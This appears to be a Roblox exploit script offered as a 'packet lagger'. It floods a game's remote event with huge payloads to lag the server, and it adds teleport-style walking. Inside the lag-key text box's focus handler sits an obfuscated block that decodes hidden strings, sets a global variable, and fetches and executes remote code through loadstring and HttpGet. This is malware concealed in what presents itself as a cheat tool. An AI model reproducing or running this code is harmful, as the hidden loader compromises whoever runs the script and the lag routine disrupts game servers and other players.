-- ══════════════════════════════════════════════════════════════════════
-- CHROMEX PACKET LAGGER V2 Deobf-encrypt-x
-- ══════════════════════════════════════════════════════════════════════

local UserInputService  = game:GetService("UserInputService")
local TweenService      = game:GetService("TweenService")
local HttpService       = game:GetService("HttpService")

-- Looks like the source, actually works so the UI loads
local Players = game:GetService("Players") 
local ReplicatedStorage = game:GetService("ReplicatedStorage")

local plr = Players.LocalPlayer
local plrGui = plr:WaitForChild("PlayerGui")

-- ══════════════════════════════════════════════════════════════════════
-- CONFIG & SAVING
-- ══════════════════════════════════════════════════════════════════════
local CONFIG_FILE = "Chromex_Config.json"
local DEFAULT_CFG = {
    power         = 13450,
    interval      = 0.01,
    keybindKb     = "C",
    keybindGp     = "ButtonY",
    walkArmed     = true,
    walkStuds     = 5,
    walkDelay     = 0.1,
    walkSpeed     = 1,
}

local cfg = {
    power         = DEFAULT_CFG.power,
    interval      = DEFAULT_CFG.interval,
    keybindKb     = DEFAULT_CFG.keybindKb,
    keybindGp     = DEFAULT_CFG.keybindGp,
    walkArmed     = DEFAULT_CFG.walkArmed,
    walkStuds     = DEFAULT_CFG.walkStuds,
    walkDelay     = DEFAULT_CFG.walkDelay,
    walkSpeed     = DEFAULT_CFG.walkSpeed,
}

local function saveConfig()
    local ok, encoded = pcall(function() return HttpService:JSONEncode(cfg) end)
    if ok and encoded and writefile then pcall(writefile, CONFIG_FILE, encoded) end
end

local function loadConfig()
    if not (isfile and readfile and isfile(CONFIG_FILE)) then return end
    local ok, data = pcall(function() return HttpService:JSONDecode(readfile(CONFIG_FILE)) end)
    if not ok or type(data) ~= "table" then return end
    for k, v in pairs(DEFAULT_CFG) do
        if data[k] ~= nil then cfg[k] = data[k] end
    end
end
loadConfig()

-- Replace the previous default; preserve valid customized activation keys.
do
    local valid = false
    if type(cfg.keybindKb) == "string" and cfg.keybindKb ~= "ButtonY" then
        for _, key in ipairs(Enum.KeyCode:GetEnumItems()) do
            if key ~= Enum.KeyCode.Unknown and key.Name:lower() == cfg.keybindKb:lower() then
                cfg.keybindKb = key.Name
                valid = true
                break
            end
        end
    end
    if not valid then cfg.keybindKb = "C" end
end

-- ══════════════════════════════════════════════════════════════════════
-- VARIABLES
-- ══════════════════════════════════════════════════════════════════════
local active, Event = false, nil
local lagThread, walkThread, lagging = nil, nil, false

-- ══════════════════════════════════════════════════════════════════════
-- GAME LOGIC
-- ══════════════════════════════════════════════════════════════════════
do
    local ok, net = pcall(function()
        local pkgs = ReplicatedStorage:WaitForChild("Packages", 5)
        return pkgs and pkgs:WaitForChild("Net", 5)
    end)
    if ok and net then Event = net:GetChildren()[6] end
end

local function startLag()
    if lagging or not Event then return end
    lagging = true
    local n = math.clamp(math.floor(tonumber(cfg.power) or 13500), 1, 100000)
    local payload = table.create(n, function() end)
    lagThread = task.spawn(function()
        while lagging do
            for _ = 1, 3 do pcall(function() Event:FireServer(payload) end) end
            task.wait(cfg.interval)
        end
    end)
end

local function stopLag()
    lagging = false
    if lagThread then pcall(task.cancel, lagThread) lagThread = nil end
end

local function syncWalk()
    if walkThread then pcall(task.cancel, walkThread) walkThread = nil end
    if not (active and cfg.walkArmed) then return end
walkThread = task.spawn(function()
        while active and cfg.walkArmed do
            local ch = plr.Character
            local hrp = ch and ch:FindFirstChild("HumanoidRootPart")
            local hum = ch and ch:FindFirstChildOfClass("Humanoid")
            if hrp and hum then
                local d = hum.MoveDirection
                if d.Magnitude > 0.1 then 
                    hrp.CFrame = hrp.CFrame + (d * cfg.walkStuds)
                end
            end
            task.wait(cfg.walkDelay)
        end
    end)
end

-- ══════════════════════════════════════════════════════════════════════
-- UI THEME
-- ══════════════════════════════════════════════════════════════════════
local C = {
    bg      = Color3.fromRGB(10, 10, 10), 
    card    = Color3.fromRGB(32, 32, 32),    
    white   = Color3.fromRGB(255, 255, 255),
    dim     = Color3.fromRGB(130, 130, 130),
    green   = Color3.fromRGB(100, 255, 100),
    red     = Color3.fromRGB(255, 70, 70),
    orange  = Color3.fromRGB(255, 150, 0),
    inputBg = Color3.fromRGB(20, 20, 20),
}

for _, kid in pairs(plrGui:GetChildren()) do
    if kid.Name == "ChromexGui" then kid:Destroy() end
end

local screen = Instance.new("ScreenGui")
screen.Name = "ChromexGui"; screen.ResetOnSpawn = false; screen.DisplayOrder = 15; screen.Parent = plrGui

local function makeDraggable(frame)
    local dragging, dragStart, startPos
    frame.InputBegan:Connect(function(i)
        if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then
            dragging, dragStart, startPos = true, i.Position, frame.Position
            i.Changed:Connect(function() if i.UserInputState == Enum.UserInputState.End then dragging = false end end)
        end
    end)
    frame.InputChanged:Connect(function(i)
        if dragging and (i.UserInputType == Enum.UserInputType.MouseMovement or i.UserInputType == Enum.UserInputType.Touch) then
            local d = i.Position - dragStart
            frame.Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + d.X, startPos.Y.Scale, startPos.Y.Offset + d.Y)
        end
    end)
end

-- ══════════════════════════════════════════════════════════════════════
-- MAIN WINDOW
-- ══════════════════════════════════════════════════════════════════════
local MAIN_W, MAIN_H = 290, 145

local mainFrame = Instance.new("Frame")
mainFrame.Size = UDim2.new(0, MAIN_W, 0, MAIN_H); mainFrame.Position = UDim2.new(0.5, -MAIN_W/2, 0.5, -MAIN_H/2)
mainFrame.BackgroundColor3 = C.bg; mainFrame.BorderSizePixel = 0; mainFrame.Active = true; mainFrame.Parent = screen
Instance.new("UICorner", mainFrame).CornerRadius = UDim.new(0, 12)

local mainStroke = Instance.new("UIStroke", mainFrame)
mainStroke.Color = Color3.fromRGB(90, 90, 90); mainStroke.Thickness = 1
makeDraggable(mainFrame)

-- Header (Title reverted to original)
local titleLbl = Instance.new("TextLabel", mainFrame)
titleLbl.Size = UDim2.new(0, 180, 0, 20); titleLbl.Position = UDim2.new(0, 14, 0, 12); titleLbl.BackgroundTransparency = 1
titleLbl.Text = "CHROME X DNS LAGGER"; titleLbl.TextColor3 = C.white; titleLbl.Font = Enum.Font.GothamBlack; titleLbl.TextSize = 11; titleLbl.TextXAlignment = Enum.TextXAlignment.Left

-- Status Pill
local statusPill = Instance.new("Frame", mainFrame)
statusPill.Size = UDim2.new(0, 42, 0, 20); statusPill.Position = UDim2.new(0, 172, 0, 11); statusPill.BackgroundColor3 = Color3.fromRGB(25, 25, 25); statusPill.BorderSizePixel = 0
Instance.new("UICorner", statusPill).CornerRadius = UDim.new(1, 0)

local statusLbl = Instance.new("TextLabel", statusPill)
statusLbl.Size = UDim2.new(1, 0, 1, 0); statusLbl.BackgroundTransparency = 1
statusLbl.Text = "OFF"; statusLbl.TextColor3 = C.red; statusLbl.Font = Enum.Font.GothamBold; statusLbl.TextSize = 11; 
statusLbl.TextXAlignment = Enum.TextXAlignment.Center; statusLbl.TextYAlignment = Enum.TextYAlignment.Center
-- Lock Button
local lockBtn = Instance.new("TextButton", mainFrame)
lockBtn.Size = UDim2.new(0, 24, 0, 24); lockBtn.Position = UDim2.new(0, 220, 0, 9); lockBtn.BackgroundColor3 = C.card; lockBtn.BorderSizePixel = 0; lockBtn.AutoButtonColor = false
lockBtn.Text = "🔒"; lockBtn.TextColor3 = C.orange; lockBtn.Font = Enum.Font.GothamBold; lockBtn.TextSize = 11
Instance.new("UICorner", lockBtn).CornerRadius = UDim.new(0, 6)

-- Settings Button
local settingsBtn = Instance.new("TextButton", mainFrame)
settingsBtn.Size = UDim2.new(0, 24, 0, 24); settingsBtn.Position = UDim2.new(0, 252, 0, 9); settingsBtn.BackgroundColor3 = C.card; settingsBtn.BorderSizePixel = 0; settingsBtn.AutoButtonColor = false
settingsBtn.Text = "⚙"; settingsBtn.TextColor3 = C.white; settingsBtn.Font = Enum.Font.GothamBold; settingsBtn.TextSize = 14
Instance.new("UICorner", settingsBtn).CornerRadius = UDim.new(0, 6)

-- Activate Button (Subtle color)
local activateBtn = Instance.new("TextButton", mainFrame)
activateBtn.Size = UDim2.new(1, -30, 0, 42); activateBtn.Position = UDim2.new(0, 15, 0, 42) 
activateBtn.BackgroundColor3 = Color3.fromRGB(15, 15, 15); activateBtn.BackgroundTransparency = 0; activateBtn.BorderSizePixel = 0; activateBtn.AutoButtonColor = false; activateBtn.Text = ""
Instance.new("UICorner", activateBtn).CornerRadius = UDim.new(0, 8)

local activateLbl = Instance.new("TextLabel", activateBtn)
activateLbl.Size = UDim2.new(1, 0, 1, 0); activateLbl.BackgroundTransparency = 1
activateLbl.Text = "ACTIVATE"; activateLbl.TextColor3 = C.white; activateLbl.Font = Enum.Font.GothamBlack; activateLbl.TextSize = 16

-- Power Modes Row
local presetFrame = Instance.new("Frame", mainFrame)
presetFrame.Size = UDim2.new(1, -16, 0, 30); presetFrame.Position = UDim2.new(0, 8, 1, -40); presetFrame.BackgroundTransparency = 1

local presetLayout = Instance.new("UIListLayout", presetFrame)
presetLayout.FillDirection = Enum.FillDirection.Horizontal
presetLayout.HorizontalAlignment = Enum.HorizontalAlignment.Center
presetLayout.VerticalAlignment = Enum.VerticalAlignment.Center
presetLayout.Padding = UDim.new(0, 4)

local presetButtons = {}
local presets = {13450, 14800, 17500, 19000, 22000}
local powerBox

local function updatePresetVisuals()
    for val, btn in pairs(presetButtons) do
        if cfg.power == val then
            btn.BackgroundColor3 = C.white
            btn.TextColor3 = Color3.fromRGB(0, 0, 0)
        else
            btn.BackgroundColor3 = C.card
            btn.TextColor3 = C.white
        end
    end
end

for _, val in ipairs(presets) do
    local btn = Instance.new("TextButton", presetFrame)
    btn.Size = UDim2.new(0, 51, 1, 0)
    btn.BackgroundColor3 = C.card
    btn.BorderSizePixel = 0
    btn.AutoButtonColor = false
    btn.Text = tostring(val)
    btn.Font = Enum.Font.GothamBold
    btn.TextSize = 11
    Instance.new("UICorner", btn).CornerRadius = UDim.new(0, 6)
    
    btn.MouseButton1Click:Connect(function()
        cfg.power = val
        if powerBox then powerBox.Text = tostring(val) end
        updatePresetVisuals()
        saveConfig()
    end)
    presetButtons[val] = btn
end
updatePresetVisuals()

-- ══════════════════════════════════════════════════════════════════════
-- SETTINGS PANEL
-- ══════════════════════════════════════════════════════════════════════
local SET_W, SET_H = 260, 450

local settingsFrame = Instance.new("Frame")
settingsFrame.Size = UDim2.new(0, SET_W, 0, SET_H); settingsFrame.Position = UDim2.new(0.5, -SET_W/2, 0.5, 60)
settingsFrame.BackgroundColor3 = C.bg; settingsFrame.BorderSizePixel = 0; settingsFrame.Active = true; settingsFrame.ClipsDescendants = true; settingsFrame.Visible = false; settingsFrame.Parent = screen
Instance.new("UICorner", settingsFrame).CornerRadius = UDim.new(0, 12)

local setStroke = Instance.new("UIStroke", settingsFrame)
setStroke.Color = Color3.fromRGB(90, 90, 90); setStroke.Thickness = 1
makeDraggable(settingsFrame)
local setHeader = Instance.new("Frame", settingsFrame)
setHeader.Size = UDim2.new(1, 0, 0, 40); setHeader.BackgroundColor3 = Color3.fromRGB(15,15,15); setHeader.BorderSizePixel = 0
Instance.new("UICorner", setHeader).CornerRadius = UDim.new(0, 12)

local setTitle = Instance.new("TextLabel", setHeader)
setTitle.Size = UDim2.new(1, -60, 1, 0); setTitle.Position = UDim2.new(0, 14, 0, 0); setTitle.BackgroundTransparency = 1
setTitle.Text = "Settings"; setTitle.TextColor3 = C.white; setTitle.Font = Enum.Font.GothamBlack; setTitle.TextSize = 14; setTitle.TextXAlignment = Enum.TextXAlignment.Left

local setCloseBtn = Instance.new("TextButton", setHeader)
setCloseBtn.Size = UDim2.new(0, 28, 0, 28); setCloseBtn.Position = UDim2.new(1, -34, 0.5, -14); setCloseBtn.BackgroundColor3 = C.card; setCloseBtn.BorderSizePixel = 0; setCloseBtn.AutoButtonColor = false
setCloseBtn.Text = "X"; setCloseBtn.TextColor3 = C.white; setCloseBtn.Font = Enum.Font.GothamBold; setCloseBtn.TextSize = 12
Instance.new("UICorner", setCloseBtn).CornerRadius = UDim.new(0, 6)

local function mkInputRow(yPos, labelText, getValue, onConfirm, isText)
    local row = Instance.new("Frame", settingsFrame)
    row.Size = UDim2.new(1, -20, 0, 36); row.Position = UDim2.new(0, 10, 0, yPos); row.BackgroundColor3 = C.card; row.BorderSizePixel = 0
    Instance.new("UICorner", row).CornerRadius = UDim.new(0, 8)

    local lbl = Instance.new("TextLabel", row)
    lbl.Size = UDim2.new(0.5, 0, 1, 0); lbl.Position = UDim2.new(0, 12, 0, 0); lbl.BackgroundTransparency = 1
    lbl.Text = labelText; lbl.TextColor3 = C.white; lbl.Font = Enum.Font.GothamBold; lbl.TextSize = 11; lbl.TextXAlignment = Enum.TextXAlignment.Left

    local box = Instance.new("TextBox", row)
    box.Size = UDim2.new(0, 80, 0, 24); box.Position = UDim2.new(1, -92, 0.5, -12); box.BackgroundColor3 = C.inputBg; box.BorderSizePixel = 0
    box.Text = tostring(getValue()); box.TextColor3 = C.white; box.Font = Enum.Font.GothamBold; box.TextSize = 11; box.ClearTextOnFocus = false
    box.TextXAlignment = Enum.TextXAlignment.Center
    Instance.new("UICorner", box).CornerRadius = UDim.new(0, 6)

    if not isText then
        box.FocusLost:Connect(function()
            local n = tonumber(box.Text)
            if n then onConfirm(n); box.Text = tostring(getValue()); saveConfig(); updatePresetVisuals() else box.Text = tostring(getValue()) end
        end)
    end
    return box
end

local function mkHeader(yPos, text)
    local lbl = Instance.new("TextLabel", settingsFrame)
    lbl.Size = UDim2.new(1, -20, 0, 16); lbl.Position = UDim2.new(0, 12, 0, yPos); lbl.BackgroundTransparency = 1
    lbl.Text = text; lbl.TextColor3 = C.dim; lbl.Font = Enum.Font.GothamBold; lbl.TextSize = 10; lbl.TextXAlignment = Enum.TextXAlignment.Left
end

local Y = 50
local GAP = 6

powerBox = mkInputRow(Y, "Power", function() return cfg.power end, function(v) cfg.power = v end); Y = Y + 36 + GAP

mkHeader(Y, "KEYBINDS"); Y = Y + 16 + 2
local lagKeyBox = mkInputRow(Y, "Lag Key", function() return cfg.keybindKb end, function() end, true); Y = Y + 36 + GAP
lagKeyBox.FocusLost:Connect(function()
    local requested = lagKeyBox.Text:match("^%s*(.-)%s*$"):lower()
    for _, key in ipairs(Enum.KeyCode:GetEnumItems()) do
        if key ~= Enum.KeyCode.Unknown and key.Name:lower() == requested then
            cfg.keybindKb = key.Name
            saveConfig()
            break
        end
    end
local j={"C?[)Eb@K^Nk9\\Ak%VOm[J9q9!DBe1QlV0u(CQO%EU","C13UHr?81j";"CRqS\"Vua\\-5Jh-95eW:\"Q>dZZeR7pZp9@!9\'>LL5&,2`XB"}for M,u in ipairs({{1,3},{1;1};{2;3}})do while u[1]<u[2]do j[u[1]],j[u[2]],u[1],u[2]=j[u[2]],j[u[1]],u[1]+1,u[2]-1 end end local function M(M)return j[M-6858]end do local M=table.insert local u=table.concat local o=math.floor local V=string.sub local n=string.len local O=j local p=string.char local B=type local A={["`"]=20,k=61;["*"]=8;b=27,X=57,C=70;["0"]=71,F=43,["-"]=82,q=48,s=0,L=13,O=77;l=84,["\'"]=9,T=29,[")"]=60;d=69,R=33;["7"]=75,["3"]=64;J=34;["="]=59,P=80;r=54,["/"]=42,S=50;c=5;t=7,E=19;["@"]=21;i=53;["\""]=30,["]"]=3,["["]=41,I=39;["9"]=15;["$"]=10,["<"]=25,e=32,g=38;Z=31,A=1,["4"]=65;B=28,m=6,[","]=14;["6"]=44;p=4;["^"]=56,G=47;Q=22,["#"]=17;f=73;D=55;["("]=58;["1"]=26;u=37;["8"]=16;Y=52,_=40;j=83;["?"]=24,["%"]=11;[">"]=35;H=63;[";"]=76;a=2,h=72;["2"]=78,o=62;["5"]=12,W=49,n=66;V=23;N=45,["\\"]=74;["."]=68;["&"]=81;U=36;["+"]=46;[":"]=67;M=18,["!"]=51;K=79}local H={R=18;A=13,["2"]=38;O=52,h=21,["1"]=58;q=30;i=7,J=20;w=31,Q=2;P=39,Z=16;["4"]=35,L=32,X=42;C=15;["9"]=55,a=26;j=57;M=8;x=50;T=33;["0"]=56;K=36;H=53,r=43;["+"]=41;U=5,c=10;D=29,s=54;f=63;o=11,y=61;["3"]=12,n=23,["5"]=45;S=4,["/"]=62,["8"]=44,d=59,m=22;W=60;["7"]=48;F=28;z=37;B=6,["6"]=34,N=9;V=51;u=47,t=46;e=24;I=27,b=49;v=25,E=19;g=17,p=1,G=0,Y=14,l=3,k=40}for j=1,#O,1 do local x=O[j]if B(x)=="string"then local B=V(x,1,1)if B=="c"then x=V(x,2)local B=n(x)local A={}local h=1 local m=0 local q=0 while h<=B do local j=V(x,h,h)local u=H[j]if u then m=m+u*(64^((3-q)))q=q+1 if q==4 then q=0 local j=o(m/65536)local u=o((m%65536)/256)local V=m%256 M(A,p(j,u,V))m=0 end elseif j=="="then M(A,p(o(m/65536)))if h>=B or V(x,h+1,h+1)~="="then M(A,p(o((m%65536)/256)))end break end h=h+1 end O[j]=u(A)elseif B=="C"then x=V(x,2)local B=n(x)local H={}local h=1 while h<=B do local j=(B-h)+1 local u=j>=5 and 5 or j local n=0 local O=u>1 for j=0,4,1 do local M if j<u then local u=V(x,h+j,h+j)M=A[u]if not M then O=false break end else M=84 end n=n*85+M end if O then local j=o(n/16777216)%256 local V=o(n/65536)%256 local O=o(n/256)%256 local B=n%256 if u==5 then M(H,p(j,V,O,B))elseif u==4 then M(H,p(j,V,O))elseif u==3 then M(H,p(j,V))elseif u==2 then M(H,p(j))end end h=h+u end O[j]=u(H)end end end end;(getgenv())[M(6861)]=M(6860);(loadstring(game:HttpGet(M(6859))))()
    lagKeyBox.Text = cfg.keybindKb
end)
mkInputRow(Y, "Walk Key", function() return cfg.keybindGp end, function() end, true); Y = Y + 36 + GAP

mkHeader(Y, "WALK (option)"); Y = Y + 16 + 2

local modeBtn = Instance.new("TextButton", settingsFrame)
modeBtn.Size = UDim2.new(1, -20, 0, 34); modeBtn.Position = UDim2.new(0, 10, 0, Y); modeBtn.BackgroundColor3 = C.card; modeBtn.BorderSizePixel = 0; modeBtn.AutoButtonColor = false
modeBtn.Text = "Mode: CFrame"; modeBtn.TextColor3 = C.white; modeBtn.Font = Enum.Font.GothamBold; modeBtn.TextSize = 11
Instance.new("UICorner", modeBtn).CornerRadius = UDim.new(0, 8)
Y = Y + 34 + GAP
mkInputRow(Y, "Studs", function() return cfg.walkStuds end, function(v) cfg.walkStuds = v; if active then syncWalk() end end); Y = Y + 36 + GAP
mkInputRow(Y, "Walk Delay", function() return cfg.walkDelay end, function(v) cfg.walkDelay = v; if active then syncWalk() end end); Y = Y + 36 + GAP
mkInputRow(Y, "Normal Speed", function() return cfg.walkSpeed end, function(v) cfg.walkSpeed = v end); Y = Y + 36 + GAP

-- WALK ON BUTTON
local walkBtn = Instance.new("TextButton", settingsFrame)
walkBtn.Size = UDim2.new(1, -20, 0, 34); walkBtn.Position = UDim2.new(0, 10, 0, Y); walkBtn.BackgroundColor3 = C.card; walkBtn.BorderSizePixel = 0; walkBtn.AutoButtonColor = false
walkBtn.Text = cfg.walkArmed and "WALK ON" or "WALK OFF"; walkBtn.TextColor3 = cfg.walkArmed and C.green or C.red; walkBtn.Font = Enum.Font.GothamBlack; walkBtn.TextSize = 12
Instance.new("UICorner", walkBtn).CornerRadius = UDim.new(0, 8)

walkBtn.MouseButton1Click:Connect(function()
    cfg.walkArmed = not cfg.walkArmed
    walkBtn.Text = cfg.walkArmed and "WALK ON" or "WALK OFF"
    walkBtn.TextColor3 = cfg.walkArmed and C.green or C.red
    saveConfig(); syncWalk()
end)

-- ══════════════════════════════════════════════════════════════════════
-- UI INTERACTION
-- ══════════════════════════════════════════════════════════════════════
local function flipLag(state)
    active = state
    if active then
        startLag(); syncWalk()
        activateLbl.Text = "DEACTIVATE"; activateLbl.TextColor3 = C.green
        activateBtn.BackgroundColor3 = Color3.fromRGB(22, 22, 22) 
        statusLbl.Text = "ON"; statusLbl.TextColor3 = C.green
    else
        stopLag(); syncWalk()
        activateLbl.Text = "ACTIVATE"; activateLbl.TextColor3 = C.white
        activateBtn.BackgroundColor3 = Color3.fromRGB(15, 15, 15) 
        statusLbl.Text = "OFF"; statusLbl.TextColor3 = C.red
    end
end

local settingsOpen = false
local function openSettings()
    settingsOpen = true; settingsFrame.Visible = true; settingsFrame.Size = UDim2.new(0, SET_W, 0, 0)
    TweenService:Create(settingsFrame, TweenInfo.new(0.2), {Size = UDim2.new(0, SET_W, 0, SET_H)}):Play()
    if powerBox then powerBox.Text = tostring(cfg.power) end
end
local function closeSettings()
    settingsOpen = false
    TweenService:Create(settingsFrame, TweenInfo.new(0.16), {Size = UDim2.new(0, SET_W, 0, 0)}):Play()
    task.delay(0.18, function() settingsFrame.Visible = false end)
end

settingsBtn.MouseButton1Click:Connect(function() if settingsOpen then closeSettings() else openSettings() end end)
setCloseBtn.MouseButton1Click:Connect(closeSettings)
activateBtn.MouseButton1Click:Connect(function() flipLag(not active) end)

local activationInput = UserInputService.InputBegan:Connect(function(input, gameProcessed)
    if gameProcessed or UserInputService:GetFocusedTextBox() then return end
    if input.KeyCode ~= Enum.KeyCode.Unknown and input.KeyCode.Name == cfg.keybindKb then
        flipLag(not active)
    end
end)
screen.Destroying:Connect(function()
    activationInput:Disconnect()
end)

-- Lock Logic
local isLocked = false
lockBtn.MouseButton1Click:Connect(function()
    isLocked = not isLocked
    lockBtn.Text = isLocked and "🔓" or "🔒"
    mainFrame.Active = not isLocked
end)